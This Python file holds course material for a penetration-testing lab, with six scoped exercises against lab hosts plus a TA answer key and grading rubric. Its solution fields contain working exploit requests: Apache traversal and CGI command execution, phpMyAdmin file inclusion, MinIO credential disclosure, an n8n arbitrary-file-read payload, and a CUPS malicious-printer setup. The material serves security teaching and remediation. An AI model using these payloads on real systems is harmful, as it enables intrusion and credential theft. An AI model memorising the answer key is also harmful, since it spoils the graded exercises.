"""Course manuscripts. Student and TA text remain separate at export."""
PIN = '9b90d4276f84feed6333286afeb7e1250379a1da'
VULHUB = 'https://github.com/vulhub/vulhub/tree/' + PIN + '/'
CVE_CUPS = 'https://raw.githubusercontent.com/CVEProject/cvelistV5/main/cves/2024/47xxx/CVE-2024-47177.json'
COMMON_RUBRIC = [
    ('Scope and preparation', 10, 'VPN route 5, exact target and boundaries 3, cleanup statement 2'),
    ('Service enumeration', 15, 'Bounded scan 5, HTTP evidence 5, supported product or version evidence 5'),
    ('Vulnerability analysis', 20, 'Relevant advisory and prerequisites 10, root cause 5, impact limits 5'),
    ('Controlled proof', 35, 'Target-specific evidence listed in the TA answer key'),
    ('Remediation and retest', 15, 'Effective fix 8, reproducible negative test and healthy baseline 7'),
    ('Report quality', 5, 'Traceable evidence 3, references and clear explanation 2'),
]

LABS = [
 dict(id='A1', key='apache', title='Apache path traversal and command execution',
      target='10.8.1.10', ports='80 TCP', url='http://10.8.1.10/',
      cve='CVE-2021-41773', time='75 to 90 minutes',
      goal='Explain how URL normalization and filesystem permissions interact, then distinguish file disclosure from command execution.',
      context='A small web server serves a public landing page. Your job is to determine whether a request can escape the intended document directory and whether CGI changes the impact.',
      access='No application account is required. The TA supplies a fresh proof token. Use only /etc/passwd for file-read proof and id plus your token for command proof.',
      tasks=[
          'Record the tunnel route. Scan only TCP 80 on 10.8.1.10 with service detection. Save a normal landing-page request and describe what the banner does and does not prove.',
          'Read the Apache advisory. Identify the affected release, the access-control prerequisite, and the extra condition required for CGI command execution.',
          'Construct one encoded traversal request to read the container file /etc/passwd. Compare it with a request for an invented missing file. Preserve the raw URL so a tool does not normalize the evidence away.',
          'With the configured CGI path, run only id and print your TA-issued token in the response. Capture the request and output. Explain why a container UID is not proof of control over the physical host.',
          'Write one finding with the two demonstrated impacts. Propose a production fix and a retest that rejects traversal while the normal landing page still works.'
      ],
      questions=[
          'Why can a URL parser change the result before the request reaches Apache?',
          'Which configuration choices allow the file read and the CGI command proof?',
          'Why is Apache 2.4.50 an incomplete production remediation recommendation?',
          'What evidence supports your actual privilege and scope claims?'
      ],
      extra='No reverse shell, password-file collection, shell upload, persistence, or host escape is needed.',
      proof='A raw traversal request and a short root account line from /etc/passwd, a negative control, and CGI output containing your fresh token plus uid information.',
      refs=['https://httpd.apache.org/security/vulnerabilities_24.html', VULHUB+'httpd/CVE-2021-41773'],
      solution=[
          'A normal GET should identify the Apache landing page. Headers and Nmap are supporting evidence. The encoded /icons/ traversal establishes file disclosure only when the returned body includes a real account record, rather than an error page echoing the requested path.',
          'Use curl --path-as-is when reproducing the encoded path. The deployed configuration grants access outside the document root and enables CGI modules. The CGI /bin/sh request runs a short body containing echo for the CGI header separator, the fresh token, and id.',
          'Record the actual UID and account name. Do not require root as the answer. No container command proves host-root access, and no reverse shell is required.',
      ],
      commands=[
          "curl --noproxy '*' --max-time 10 --path-as-is \\\n+  'http://10.8.1.10/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'",
          "curl --noproxy '*' --max-time 10 --path-as-is \\\n+  --data 'echo; printf CPEG_s01_7d3a; id' \\\n+  'http://10.8.1.10/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh'",
      ],
      expected='File body contains a root account entry such as root:x:0:0:... and the command response contains the fresh token and uid=. Exact UID and filesystem records vary. Missing-file content must not satisfy either proof.',
      proof_rubric=[('File read with raw request and account data',15),('CGI response with id output',15),('Fresh token links the response to the attempt',5)],
      answers=[
          'A client may resolve dot segments before transmission. --path-as-is or an equivalent raw HTTP request preserves the attack path.',
          'File access outside the alias must be permitted. Command execution additionally requires an enabled CGI handler on the traversed path.',
          '2.4.50 addressed the initial issue incompletely. CVE-2021-42013 also affects 2.4.50. Recommend a current supported, fixed Apache release and restrictive filesystem/CGI configuration.',
          'The response proves execution as the container server process. It does not establish physical-host compromise or access to office systems.'
      ],
      fix='Upgrade production Apache to a supported fixed release, restore restrictive directory access, and disable unnecessary CGI. Explain the historical incomplete fix in 2.4.50. Do not patch the shared teaching container.',
      retest='Repeat the same traversal and CGI paths on a separately patched instance. Expect rejection or a non-disclosing response, no token or uid output, and a healthy normal page.',
      troubleshoot='A 404 may reflect a normalized path or wrong alias. A 403 can mean restrictive access is working. CGI failure does not invalidate separately proven file disclosure. Compare the recorded URL with the request received by the proxy.'),
 dict(id='A2', key='langflow', title='Langflow public flow trust boundary',
      target='10.8.1.11', ports='7860 TCP', url='http://10.8.1.11:7860/',
      cve='CVE-2026-33017', time='90 to 120 minutes',
      goal='Trace untrusted graph data into server-side Python execution and explain why a login page alone does not secure a public endpoint.',
      context='An administrator has shared a playground flow. The site requires a login for administration, but the shared flow has a public build interface.',
      access='Use the public flow UUID e8b4f8c2-7a1d-4e5f-9b3c-2a6d8f0e1b4a. Work from a fresh browser or HTTP client without an authenticated session. A client_id tracking cookie is allowed. The TA supplies a unique token.',
      tasks=[
          'Verify the VPN route and enumerate only TCP 7860 on 10.8.1.11. Capture the landing page and explain why its login form does not establish that every API requires authentication.',
          'Research the public build API. Identify what a caller must know, which supplied field replaces stored flow data, and which component feature evaluates Python code.',
          'Build a minimal custom-component request that runs only id and includes your TA token in a deliberate exception. Submit it to the shared flow build endpoint. Record the job identifier returned by the server.',
          'Read events for that job using the same client_id. Capture your token and uid output in the build error event. Preserve the request headers to show that no login session or Authorization header was used.',
          'Explain why a build error can still prove execution. Recommend a production correction to the trust boundary and describe a retest that preserves intended public-flow behavior.'
      ],
      questions=[
          'What is the difference between a tracking cookie and proof of an authenticated user?',
          'Why is enabling a login page or disabling automatic login insufficient here?',
          'What do the submitted data, returned job ID, and later event jointly establish?',
          'Which further impacts remain conditional on process permissions and deployment?'
      ],
      extra='Use the seeded shared flow. Do not create persistent users, replace other students\' flows, access secrets, install packages in the target, or create a reverse shell.',
      proof='The public build request, returned job ID, corresponding event response with your token and uid, and headers demonstrating the unauthenticated context.',
      refs=['https://github.com/advisories/GHSA-vwmf-pq79-vjvx',VULHUB+'langflow/CVE-2026-33017'],
      solution=[
          'The prepared image is Langflow 1.8.1 with automatic login disabled and a seeded PUBLIC flow. The public UUID is intentionally supplied to students. Do not require them to guess it or use administrator credentials.',
          'The public build endpoint accepts data containing a custom component. The reference script inserts a module-level assignment whose deliberately raised exception contains the fresh token and id output. Code can run during compilation before later class validation fails.',
          'The response normally returns job_id. Poll the corresponding events endpoint with the same client_id cookie and locate the error event containing both the token and uid=. A job ID or an error alone is insufficient proof.',
      ],
      commands=[
          'python3 scripts/reference_checks.py langflow --token CPEG_s01_7d3a',
          '# Helper saves langflow-payload.json and the build/events responses.\n# Public build path:\n/api/v1/build_public_tmp/<PUBLIC_FLOW_UUID>/flow\n# Poll path:\n/api/v1/build_public_tmp/<JOB_ID>/events?event_delivery=polling'
      ],
      expected='An error event includes the fresh token and output containing uid=. The error is intentional. Do not grade against a fixed response size, exact exception formatting, or uid=0.',
      proof_rubric=[('Unauthenticated context and public build request',10),('Corresponding event contains actual id output',15),('Fresh token and job ID link submission to result',10)],
      answers=[
          'client_id identifies a public client but is not an authenticated account token. The proof must omit login credentials and authenticated cookies.',
          'The vulnerable public endpoint still accepts caller-supplied executable graph data. Administrative login settings do not remove that parameter or sandbox the code.',
          'Together they trace the supplied graph into execution in a specific job. A reflected token without id output would only show reflection.',
          'Execution occurs as the server process in the container. Access to other secrets, host compromise, persistence, and lateral movement require additional evidence and are outside this exercise.'
      ],
      fix='For this CVE, the advisory identifies 1.9.0 as the first fixed Langflow release. Recommend a currently supported fixed release and removal of untrusted graph replacement on the public endpoint. Review custom-code execution permissions.',
      retest='On a patched copy, replay the submitted data override and verify rejection or ignored input, absence of token/uid output, and successful intended execution of the stored shared flow.',
      troubleshoot='A missing public flow, changed UUID, missing client_id, or mismatched event cookie can break the reproduction. Check initialization and the seeded flow before judging the student. Do not enable AUTO_LOGIN as a workaround.'),
 dict(id='A3', key='phpmyadmin', title='phpMyAdmin local file inclusion',
      target='10.8.1.12', ports='80 TCP', url='http://10.8.1.12/',
      cve='CVE-2018-12613', time='60 to 90 minutes',
      goal='Explain an include-path validation failure and distinguish local file inclusion from SQL injection and remote file inclusion.',
      context='A phpMyAdmin 4.8.1 teaching instance uses configuration-based database login. You will examine how an allowed page selection can become a filesystem path.',
      access='The seeded lab signs in using its configuration. Preserve the resulting phpMyAdmin session cookie for your own request sequence. Do not guess administrator passwords. Only /etc/passwd may be read.',
      tasks=[
          'Verify the VPN route. Enumerate only TCP 80 at 10.8.1.12 and capture the phpMyAdmin page, version evidence, and observed login behavior.',
          'Read PMASA-2018-4. Describe the target parameter, the page allowlist, and how decoding can change the meaning of a value after it passes a check.',
          'Construct a target value that uses the vulnerable page-selection path to read /etc/passwd. Retain any lab session cookie and preserve the complete request and returned account data.',
          'Use an invented missing file as a negative control. Explain why visible filesystem contents establish a read, while an include warning or HTTP 200 alone does not.',
          'Write a finding with the observed authentication context, demonstrated file-read impact, and a production patch/retest plan. Stop at file inclusion.'
      ],
      questions=[
          'Why does this result demonstrate local file inclusion rather than SQL injection?',
          'How do you explain authentication requirements in the vendor advisory versus this lab?',
          'Does a root entry in /etc/passwd prove that the web process runs as root?',
          'Why does file-read evidence not by itself establish PHP code execution?'
      ],
      extra='Do not poison sessions with PHP, dump databases, change records, include secret configuration files, or attempt a second-stage RCE payload.',
      proof='A normal session baseline, complete crafted target URL, a short returned account entry, a missing-file comparison, and a precise statement of what the read proves.',
      refs=['https://www.phpmyadmin.net/security/PMASA-2018-4/',VULHUB+'phpmyadmin/CVE-2018-12613'],
      solution=[
          'Start with the landing page and keep the lab-generated session cookie. The prepared configuration selects the lab database without requiring a student to type credentials. The MySQL backend at 10.8.1.13 is not a direct student target.',
          'The known reproduction uses the target parameter and the double-encoded query delimiter %253f. Include /etc/passwd through the allowed db_sql.php prefix. The reference helper uses a private CookieJar after its initial GET.',
          'A normal /etc/passwd record is sufficient. A warning revealing a path is useful evidence of behavior but does not earn file-content proof points. The upstream folder heading says remote file inclusion, but this exercise demonstrates local file inclusion.'
      ],
      commands=[
          'python3 scripts/reference_checks.py phpmyadmin --token CPEG_s01_7d3a',
          "curl --noproxy '*' --max-time 10 -c pma-cookies.txt \\\n+  -o pma-home.html http://10.8.1.12/\ncurl --noproxy '*' --max-time 10 -b pma-cookies.txt --path-as-is \\\n+  'http://10.8.1.12/index.php?target=db_sql.php%253f/../../../../../../../../etc/passwd'"
      ],
      expected='The body contains a real container account record, potentially mixed with other phpMyAdmin output. Compare with an invented missing path. Do not require a specific session ID or line count.',
      proof_rubric=[('Request and returned filesystem account data',20),('Missing-file control distinguishes content from an error',10),('Own session context is recorded accurately',5)],
      answers=[
          'The request causes server-side PHP to include a local filesystem file through page routing. It does not submit a database query, and the selected file is not a remote URL.',
          'The advisory generally requires authentication and lists exceptions. This lab uses config authentication, so the database session is established for the visitor. Do not generalize its convenient login to all deployments.',
          'No. /etc/passwd normally includes a root record regardless of the web worker UID. Reading that file is not an id command.',
          'Interpreting attacker-controlled PHP from an included file would need additional prerequisites. This assignment intentionally does not perform session poisoning or code execution.'
      ],
      fix='The historical fix is phpMyAdmin 4.8.2. Recommend a current supported fixed release, stricter include selection, and appropriate filesystem restrictions. Config authentication is also inappropriate for public production administration.',
      retest='On a patched copy, the same target value must not return filesystem account data. Verify that permitted page routing and authorized login continue working.',
      troubleshoot='A new empty cookie context, URL normalization, or session expiry can change the result. Confirm database readiness and configuration before assigning blame. Do not attempt direct MySQL access to solve a session problem.'),
 dict(id='A4', key='cups', title='CUPS printer discovery and print execution',
      target='10.8.1.14', ports='631 TCP and UDP', url='http://10.8.1.14:631/',
      cve='CVE-2024-47076, CVE-2024-47175 and CVE-2024-47176', time='75 to 105 minutes, self-paced',
      goal='Separate discovery, IPP metadata retrieval, printer creation, and print-triggered command execution.',
      context='The upstream lab folder is named cups-browsed/CVE-2024-47177. That historical CVE ID is now REJECTED. Use the related chain IDs in the official record when reporting this exercise.',
      access='This is self-paced. Use the provided cpeg_cups_selfcheck.py helper, which generates a unique token. Advertise only your own assigned 10.8.0.x VPN address on TCP 8000. The only intended state changes are one generated queue, one small print job, and one token-named proof file.',
      tasks=[
          'Verify the VPN route. Inspect TCP 631 and perform a single bounded UDP check. Explain why a UDP result of open|filtered does not prove either a listener or execution.',
          'Research the printer-discovery chain. Identify the roles of a discovery announcement, the IPP server, printer metadata/PPD content, and the print filter. Explain the rejected historical CVE label.',
          'Install cups-client if it is absent, then use the provided helper with the pinned evil-ipp-server checkout. The helper binds to your own VPN IP and TCP 8000, creates a high-entropy token, and sends exactly one discovery packet.',
          'Allow the helper to find only the queue matching its generated token, submit one small print job to that queue, and query only its token-named result at the read-only proof viewer, http://10.8.1.19:8080/. Do not retry the announcement repeatedly.',
          'Save the helper JSON transcript. It must contain the VPN route, callback URI, matching queue, job ID, generated token, and a proof result containing the token plus uid output. Stop the listener when the helper exits. No staff confirmation is needed.'
      ],
      questions=[
          'Why is an IPP callback not yet proof of command execution?',
          'What additional event triggers the vulnerable print filter?',
          'Why must the listener advertise a VPN IP and use port 8000 in our lab?',
          'What should a report say about the folder name CVE-2024-47177?'
      ],
      extra='Use no physical printers. Do not print to another student\'s queue, change existing queues, run repeated announcements, attempt a reverse shell, or read another token-named proof. A reset is not a reason to retry aggressively.',
      proof='The helper-generated JSON transcript showing one discovery callback, its token-matching queue, one submitted job, and a result retrieved from the read-only proof viewer containing the fresh token and uid output. Discovery alone is partial progress.',
      refs=[CVE_CUPS,'https://github.com/OpenPrinting/cups-browsed/security/advisories/GHSA-rj88-6mr5-rcw8',VULHUB+'cups-browsed/CVE-2024-47177'],
      solution=[
          'Use the pinned evil-ipp-server checkout and the course-supplied cpeg_cups_selfcheck.py helper. It validates the VPN route and permitted source address, generates a token, binds TCP 8000, and sends only one discovery datagram to the fixed CUPS target.',
          'The IPP callback proves the target fetched attacker-controlled printer metadata, but is not yet RCE proof. The helper polls CUPS for only a queue whose device URI ends in its token, then sends one small job to that queue. The job is the trigger for the injected print-filter command.',
          'The authorized target-side command writes only CPEG_<token> and id output to a named CUPS proof volume. A separate, read-only BusyBox viewer exposes only that volume at 10.8.1.19:8080. The student reads only the high-entropy token filename generated by the helper.',
          'Grade the saved JSON transcript, not an uncorroborated screenshot. It must show the matching queue and job ID plus proof body containing the generated token and uid=. The proof demonstrates execution in the CUPS container; it does not establish physical-host control.',
      ],
      commands=[
          'sudo apt update && sudo apt install -y cups-client\ngit clone https://github.com/vulhub/evil-ipp-server.git\ngit -C evil-ipp-server checkout 685b5206148b182301a90b7d2363a97a2690ef71\npython3 -m venv .venv\n.venv/bin/pip install ./evil-ipp-server',
          '.venv/bin/python cpeg_cups_selfcheck.py --upstream ./evil-ipp-server --vpn-ip 10.8.0.50\n# The helper writes cups-proof-<generated-token>.json.'
      ],
      expected='The helper reports success and writes a new JSON transcript. Its proof field contains CPEG_<generated-token> and uid=... from the CUPS container. lp or another service user is plausible. An IPP callback, queue, or job without the fresh viewer result is not RCE proof.',
      proof_rubric=[('IPP callback and token-matching queue evidence',10),('One correlated print job in the transcript',10),('Viewer proof with fresh generated token and uid output',15)],
      answers=[
          'The callback demonstrates discovery and metadata retrieval. The malicious print command has not necessarily run.',
          'A print job on the injected queue invokes the print filter. The helper records its own submission output and queue name.',
          'Target-to-learner new connections are allowed only on designated TCP callback ports. 8000 is permitted. A VM NAT address and upstream default 12345 do not fit the lab path.',
          'Preserve the folder name as source provenance, but state that CVE-2024-47177 is rejected. Reference CVE-2024-47076, CVE-2024-47175 and CVE-2024-47176 as directed by the current record.'
      ],
      fix='Use vendor-supported patched printing packages covering the chain. If discovery is unnecessary, disable cups-browsed and restrict printer discovery/IPP to trusted networks. State the print-job prerequisite.',
      retest='On a patched or appropriately disabled copy, the announcement must not lead to an injected executable PPD or a token-named viewer result after the controlled job. Verify intended authorized printing separately.',
      troubleshoot='First check VPN route, listener bind address, TCP 8000 availability, cups-client installation, and that the advertisement URI uses the VPN IP. Next check the token-matching queue and the one print job. Do not open new callback ports or retry in a loop as a workaround.'),
 dict(id='A5', key='minio', title='MinIO cluster information disclosure',
      target='10.8.1.15', ports='9000 TCP API and 9001 TCP console', url='http://10.8.1.15:9001/',
      cve='CVE-2023-28432', time='60 to 90 minutes',
      goal='Show how an unauthenticated internal cluster endpoint can expose credentials and explain the boundary between disclosure and account access.',
      context='The MinIO exercise uses three cluster nodes. Only the first node exposes the student-facing API and console. You will assess the bootstrap verification interface.',
      access='Begin without an authenticated MinIO session. No credentials are supplied. Read only the disclosure response and, if it reveals a lab credential, use that credential once for a console login. Do not modify any bucket or object.',
      tasks=[
          'Verify the VPN route and enumerate only TCP 9000 and 9001 on 10.8.1.15. Distinguish the storage API from the browser console and record a normal baseline.',
          'Read the cluster information-disclosure advisory. Explain why the distributed deployment prerequisite matters and why an internal API exposed to learners can cross a trust boundary.',
          'Send one unauthenticated request to the vulnerable bootstrap verification endpoint. Identify which returned fields disclose the root username and password. Keep raw evidence private and redact the password in the submitted report.',
          'Use the disclosed credential for one console login. Capture the authenticated landing page with secrets hidden, then log out. Do not create, delete, download, or upload objects.',
          'Separate proven disclosure from demonstrated console access and from untested object access. Recommend a production patch, credential response, and controlled retest.'
      ],
      questions=[
          'Which response fields are sensitive, and how did you establish the request was unauthenticated?',
          'What is the difference between ports 9000 and 9001?',
          'Why does a successful console login not prove that you read every stored object?',
          'Why might an exposed credential still need rotation after a software update?'
      ],
      extra='Nodes at 10.8.1.16 and 10.8.1.17 are cluster backends, not direct scan targets. Known defaults or source-file passwords alone do not prove information disclosure.',
      proof='An unauthenticated API request, redacted response fields, and one console login using the observed lab credential. No bucket or object access is required.',
      refs=['https://github.com/minio/minio/security/advisories/GHSA-6xvq-wj2x-3h3q',VULHUB+'minio/CVE-2023-28432'],
      solution=[
          'Use a fresh client for POST /minio/bootstrap/v1/verify on API port 9000 with an empty body. Inspect the JSON recursively because envelope structure can vary. The relevant result contains MINIO_ROOT_USER and MINIO_ROOT_PASSWORD.',
          'The prepared configuration uses minioadmin and minioadmin-vulhub. Keep those values in the TA package. Students must derive the credential from the disclosure response and show its provenance. Logging in with a known default earns no disclosure points by itself.',
          'Open the console at port 9001 and perform one read-only login. Record the resulting authenticated page and log out. Do not use the root credential to inventory or change stored objects.',
      ],
      commands=[
          "curl --noproxy '*' --max-time 10 -sS -X POST \\\n+  -H 'Content-Type: application/x-www-form-urlencoded' --data '' \\\n+  http://10.8.1.15:9000/minio/bootstrap/v1/verify",
          'python3 scripts/reference_checks.py minio --token CPEG_s01_7d3a\n# The helper retains raw credentials in its private evidence directory.\n# Verify the console login manually at http://10.8.1.15:9001/.'
      ],
      expected='A pre-authentication response contains credential fields. The seeded credential allows a console login if initialization completed. Generic JSON, an unauthenticated login page, or copied default credentials alone are insufficient.',
      proof_rubric=[('Unauthenticated request and actual credential fields',20),('Read-only console login with credential provenance',10),('Submission redacts the exposed secret',5)],
      answers=[
          'The leaked environment includes root credential fields. No Authorization header or authenticated MinIO cookies precede the API request.',
          '9000 serves the S3-compatible API and bootstrap path. 9001 serves the web console in this lab.',
          'A session proves credential acceptance, not an inventory, read, or modification of stored objects. Further data impact remains untested.',
          'Patching closes the leak but does not make an already observed secret unknown. Rotate exposed credentials and review use in a production response.'
      ],
      fix='The historical patched release is RELEASE.2023-03-20T20-16-18Z. Use a supported fixed production version, rotate exposed secrets, and review their use. Restrict cluster bootstrap paths as defense in depth.',
      retest='Replay the same unauthenticated bootstrap request on a patched copy and verify no credential disclosure. Confirm healthy cluster/API behavior and that the retired exposed credential no longer authenticates after rotation.',
      troubleshoot='A standalone instance or unhealthy cluster may not expose the same response. Ask staff to verify all three nodes. Do not scan the hidden backend addresses or treat a console redirect as API proof.'),
 dict(id='A6', key='n8n', title='n8n form upload content type confusion',
      target='10.8.1.18', ports='5678 TCP', url='http://10.8.1.18:5678/form/vulnerable-form',
      cve='CVE-2026-21858', time='75 to 105 minutes',
      goal='Compare a normal upload with a crafted JSON request and prove a server-side file read without taking over an account.',
      context='A public document-submission form feeds an n8n workflow that returns the submitted document. The upload field is labeled document. You will evaluate how the handler interprets incoming file metadata.',
      access='Use only the public /form/vulnerable-form endpoint, without an administrator session. A local upload proof file can contain your TA token. Only /etc/passwd and a deliberately missing file path may be used as server-side read requests.',
      tasks=[
          'Verify the VPN route and enumerate only TCP 5678 on 10.8.1.18. Open the public form and record its expected fields, upload type, and normal response behavior.',
          'Upload a small local text file containing your token through the normal form. Capture the multipart request and the response. Use fictional name/email values.',
          'Research the vulnerability. Send a JSON request that controls file metadata and requests /etc/passwd. Use the document field or its matching field-2 identifier so the seeded response node returns that binary field.',
          'Capture the actual returned filesystem contents. Repeat once using a nonexistent path and compare the results. Explain the difference between a filename, a server-side filepath, and the bytes of a real uploaded document.',
          'Write a finding limited to confirmed arbitrary file read. Explain how further compromise could become possible without reading the application database, encryption config, or forging a session.'
      ],
      questions=[
          'How do multipart upload handling and a JSON files object differ?',
          'Why must the crafted field match document or field-2 for this workflow?',
          'What proves a server-side file read rather than an echo of your local upload?',
          'Does this proof establish RCE or administrator takeover?'
      ],
      extra='Do not request the n8n database, encryption config, tokens, or environment. No cookie forgery, expression injection, account takeover, workflow edits, or RCE chaining is required.',
      proof='A normal multipart baseline using your token file, the crafted JSON request without authentication, returned /etc/passwd content, and the missing-file comparison.',
      refs=['https://github.com/n8n-io/n8n/security/advisories/GHSA-v4pr-fm98-w9pg',VULHUB+'n8n/CVE-2026-21858'],
      solution=[
          'The prepared image is n8n 1.65.0. Its seeded public workflow uses a file field named document and a Respond to Webhook node that returns the document binary field.',
          'Important adaptation: use files["field-2"] or files["document"]. The node maps field-2 to the third configured form field, document. A generic upstream files.file1 example can read a file into the wrong binary field and fail at the response node. That failure does not establish that the handler is patched.',
          'Send application/json with data for the two harmless form fields and filepath=/etc/passwd inside the document metadata. The response should contain the container account file. Use an invented missing path as the negative control.',
      ],
      commands=[
          'python3 scripts/reference_checks.py n8n --token CPEG_s01_7d3a',
          '# JSON structure saved by the helper as n8n-payload.json\n{ "data": {"field-0":"CPEG proof",\n            "field-1":"lab@example.invalid"},\n  "files": {"field-2": {"filepath":"/etc/passwd",\n    "originalFilename":"proof.txt",\n    "mimetype":"text/plain", "size":12345}} }',
          "curl --noproxy '*' --max-time 10 \\\n+  -H 'Content-Type: application/json' \\\n+  --data-binary @n8n-payload.json \\\n+  http://10.8.1.18:5678/form/vulnerable-form"
      ],
      expected='The binary response contains root:x:0:0:... and other account records, rather than the token from the normal local upload. A download filename is not itself proof. The missing-file request must not return the same account data.',
      proof_rubric=[('Server file contents with exact crafted request',20),('Multipart baseline and missing-file comparison',10),('Unauthenticated context is shown',5)],
      answers=[
          'A normal multipart parser creates trusted temporary upload metadata. The vulnerable path accepts attacker-supplied JSON metadata and copies a caller-selected existing server file.',
          'The response node selects document. A different binary property may never reach the HTTP response even when the earlier copy succeeded.',
          'The normal upload returns the student token file. The crafted request returns an account file the student did not upload. Compare the raw bodies and the negative control.',
          'No. This lab proves file access. Additional session forgery or RCE chains depend on other secrets, vulnerabilities, and configuration and are intentionally not performed.'
      ],
      fix='The vendor identifies 1.121.0 as the first fixed version for this issue. Use a currently supported fixed release. Restrict public form/webhook access until patched if necessary, and review possible prior file disclosure.',
      retest='On a patched copy, the crafted JSON file metadata must not return /etc/passwd. Verify normal multipart submission and the intended document response still work.',
      troubleshoot='Check that the workflow is active and the endpoint path is correct. If document is missing, inspect the upload-field mapping and seeded Return Document node with staff access. Do not create a new public workflow or reset shared state during class.'),
]

COMMON_SCOPE = ('Connect OpenVPN inside Kali and test only the assigned address and ports. '
    'Campus, office, peer, host and backend addresses are outside scope. Use a few manual requests. '
    'Denial of service, brute force, persistence, host escape and unrelated secret access are outside scope.')
SUBMISSION = ('Submit one PDF or DOCX named <studentID>_<labID>, plus the few text/JSON evidence files needed to reproduce your result. '
    'Include your ID, lab ID, timestamp with timezone, target, token where applicable, numbered task answers, requests and relevant responses, '
    'a short finding, remediation and retest plan, and a cleanup statement. Redact passwords and authenticated cookie values. '
    'Do not submit your .ovpn file. Screenshots support your work but do not replace exact requests.')

TA_INTRO = [
    ('Use of this guide', 'TA only. Keep this guide, scripts, raw proof responses, and grading notes out of the student release. The six handouts are independent 100-point assignments. The instructor decides schedule, grouping, and course weighting. Estimated durations are planning aids. Read the assigned handout before grading so students receive credit for exactly the required proof.'),
    ('Release readiness', 'On November 3, both lab services reported active on target host A. All six exercises answered baseline HTTP checks from that host, including MinIO readiness and the seeded n8n form. Apache has an earlier student VPN check on record. Before releasing A4, apply the CUPS self-check upgrade and run one end-to-end proof from a TA Kali VM over the VPN. Confirm the callback, token-matching queue, one print job, and proof-viewer result.'),
    ('Division of staff access', 'Run HTTP reference checks in a TA Kali VM connected with its own instructor profile. Staff with approved office administration access apply service updates and investigate outages, but do not witness or trigger routine A4 attempts. Learner VPN policy intentionally blocks host SSH. Do not distribute host SSH credentials, the CA directory, other profiles, or the TA package to students.'),
    ('Common preparation', 'Confirm the student\'s route with ip route get <assigned-target>. It should use a tunnel interface. Use nmap -sV -Pn -n -p <only-assigned-TCP-ports> <target> for a bounded baseline. For CUPS, at most a bounded UDP 631 check is needed. An HTTP status or banner alone does not confirm a vulnerability. A UDP open|filtered result is not a successful callback.'),
    ('Shared target scheduling', 'Approximately 36 learners share these services. A4 is asynchronous: each helper generates a high-entropy token and acts only on its matching queue. Other tests should use a few manual requests rather than aggressive scanners. Announce outages and reset windows. Do not recreate containers or alter shared workflows during another learner\'s attempt.'),
    ('Evidence and scoring', 'A proposed common rubric totals 100 points. Score each listed element independently and record the supporting evidence ID. A bare vulnerability scanner label earns enumeration credit at most. Give demonstrated partial progress its listed points. Equivalent tools and correct alternative proofs within scope receive equal credit. A service outage is not evidence of a failed student technique. Record the blocker and arrange an instructor-approved retry rather than inventing a successful result.'),
    ('Claim calibration', 'uid=0 inside a container does not establish root on the Docker host. A root line in /etc/passwd does not establish the web process UID. A leaked credential is not proof that all stored data was read. A callback or created queue is not proof of CUPS command execution. The token-matching proof-viewer result after the recorded job is the CUPS proof. Do not require attack stages excluded by the student handout.'),
]

TA_PREFLIGHT = [
    ('Target host checks', 'On the office target host, verify the existing firewall, routed bridge and VPN before any reference proof. These commands inspect state only. They do not install the staged additional labs.'),
    ('code', 'sudo systemctl is-active cpeg-target-a-firewall cpeg-target-a-network \\\n+  cpeg-target-a-lab openvpn-client@cpeg-target-a\nsudo systemctl is-active cpeg-target-a-extra-labs\nsudo docker compose -f /opt/cpeg-lab/target-host-a-extra/compose.yaml ps\nsudo nft list table inet cpeg_target_a'),
    ('Application checks', 'From a TA Kali VM, use the handout URLs, check all relevant routes, and record date, product evidence, and baseline behavior. MinIO must have its three nodes ready. Langflow needs the seeded PUBLIC flow. n8n needs the active form and document response node. CUPS needs UDP and TCP 631, the permitted TCP 8000 callback, and the proof viewer at 10.8.1.19:8080.'),
    ('Reference helper use', 'The helper supports only the five fixed HTTP targets and checks the Linux route before every request. It bypasses HTTP proxy environment variables, blocks redirects, caps response size and polling, and stores raw proof artifacts in a newly created private local directory. It is a reproduction aid, not an automatic grading system. It has no pass/fail effect on the gradebook.'),
    ('code', 'python3 scripts/reference_checks.py apache --token TA_20261028_7d3a\npython3 scripts/reference_checks.py langflow --token TA_20261028_8e4b\npython3 scripts/reference_checks.py phpmyadmin --token TA_20261028_9f5c\npython3 scripts/reference_checks.py minio --token TA_20261028_0a6d\npython3 scripts/reference_checks.py n8n --token TA_20261028_1b7e'),
    ('Fresh evidence tokens', 'Students generate their own CUPS tokens through the course helper. The high-entropy value is an attribution aid, not a credential. For grading, require that the same token appears in the callback URI, token-matching queue, print-job transcript, and read-only proof result.'),
    ('Cleanup and resets', 'Students stop listeners and log out. Token-named proof files contain only the token and CUPS process id. Do not inspect or delete individual learner proof files as routine grading. If the CUPS service needs a reset, announce the maintenance window; do not run compose down -v, delete named database volumes, change account passwords, or reset shared services during an active attempt. Recheck the seeded state afterward.'),
]
